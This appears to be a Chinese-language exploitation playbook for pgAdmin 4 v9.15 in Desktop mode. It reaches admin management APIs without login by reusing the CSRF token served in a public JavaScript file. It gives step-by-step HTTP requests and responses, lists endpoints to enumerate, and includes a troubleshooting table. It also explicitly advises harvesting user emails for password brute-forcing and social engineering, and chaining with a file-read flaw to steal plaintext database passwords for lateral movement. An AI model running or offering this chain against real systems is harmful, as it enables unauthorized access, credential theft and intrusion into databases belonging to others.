# pgAdmin 4 v9.15 Desktop 模式未授权管理 API 访问（CSRF token 公开泄露）

## 0. 根因与前置

- 目标 pgAdmin 4 v9.15 以 **Desktop 模式** 运行（`app_mode=Desktop`，容器内 pgadmin 用户，Alpine Linux，Python 3.14.4）。
- Desktop 模式没有真正的登录态概念：服务端不校验会话是否已认证，**但依然对所有请求（含 GET）强制 CSRF 校验**。
- CSRF token 通过 **公开静态资源** `/browser/js/utils.js` 渲染下发：

```
pgAdmin['csrf_token_header'] = 'X-pgA-CSRFToken';
pgAdmin['csrf_token'] = 'IjNkMDNiYzdl...(URL 签名 token)';
```

  该请求无需任何凭据，同时下发 `Set-Cookie: pga4_session=<sid>`。
  于是「认证」这一关被跳过，「CSRF」这一关用公开 token 直接过。

> 结果：所有 `/about/`、`/user_management/*`、`/browser/*`、`/preferences/*`、`/settings/*`、
> `/security/*`、`/file_manager/*` 管理端点全部 **未授权可达**，且被当作 admin 上下文处理。

## 1. 判据链（三步，必须同一 cookie jar）

### 1.1 取 token

```
GET /browser/js/utils.js?ver=91500 HTTP/1.1
Host: TARGET:5050
```

```
HTTP/1.1 200 OK
Content-Type: application/javascript
Set-Cookie: pga4_session=<sid>; ...

pgAdmin['csrf_token_header'] = 'X-pgA-CSRFToken';
pgAdmin['csrf_token'] = 'IjNkMDNiYzdl...(签名 token)';
```

### 1.2 确认未授权即 admin（核心判据）

```
GET /about/ HTTP/1.1
Host: TARGET:5050
Cookie: pga4_session=<same>
X-pgA-CSRFToken: <token>
Accept: application/json
```

```json
HTTP/1.1 200 OK
{"data":{
  "app_mode":"Desktop",
  "admin":true,
  "current_user":"pgadmin4@pgadmin.org",
  "python_version":"3.14.4",
  "os_details":"Alpine Linux"
}}
```

`app_mode=Desktop` + `admin=true` + 无任何登录动作 ⇒ 访问控制失效成立。
反向对照：不带 `X-pgA-CSRFToken` 时返回 `401 CSRF token is missing`。

### 1.3 管理面数据未授权读取（实测回显）

```
GET /user_management/user/
Cookie: pga4_session=<same>
X-pgA-CSRFToken: <token>
```
```json
[{"id":1,"username":"pgadmin4@pgadmin.org","role":1,"active":true},
 {"id":2,"username":"<REDACTED>@gmail.com","role":1}]
```
→ 泄露全部 pgAdmin 用户、邮箱与角色，可作为口令爆破/社工的用户名字典来源。

```
GET /browser/nodes/        -> 200（服务器/服务器组树，含已配置数据库连接信息）
GET /preferences/get_all   -> 200 application/json，约 121654 字节全量偏好配置
```

## 2. 可继续枚举的同族端点

同一 token 与 jar 下按低噪声顺序 GET（先只读，不碰写操作）：

```
/about/
/user_management/user/
/user_management/role/
/browser/nodes/
/preferences/get_all
/settings/store
/security/
/file_manager/           # 文件管理能力，任意文件读取见条目 516
```

写类端点（`/user_management/user/` POST、`/settings/store` POST、`/file_manager/save_file/`）
先确认 action 存在再动手；未授权 admin 上下文下它们大概率同样可用，但**不要盲写**，
优先把只读面（用户表、pgpass、pgadmin4.db）榨干。

## 3. 高价值落点

- `/user_management/user/` 的用户名/邮箱 → 口令爆破、身份冒充尝试；
- `/preferences/get_all` 与 `/settings/store` 中的路径、上传目录、告警/邮件配置；
- `/browser/nodes/` 中已注册的数据库主机、端口、库名 → 结合条目 516 读
  `/var/lib/pgadmin/storage/<user>_<domain>/pgpass` 拿明文口令后横向连库；
- `/about/` 中的版本、Python、OS、commit 用于精确匹配后续 CVE。

## 4. 排错

| 现象 | 原因 |
|---|---|
| 401 `CSRF token is missing` | 没带 `X-pgA-CSRFToken`，或头名与 utils.js 中 `csrf_token_header` 不一致 |
| 403 / 400 | token 与 `pga4_session` 不同源：换了 jar、并发请求互相覆盖 cookie |
| 302 / 跳登录页 | 目标为 Server 模式或已启用登录，本链不成立 |
| 404 | 端点版本差异；`ver` 参数按目标实际版本调整，或直接省略该 query |
| 200 但为 HTML 错误页 | 缺尾部斜杠（Flask 路由），或 `Accept: application/json` 缺失 |
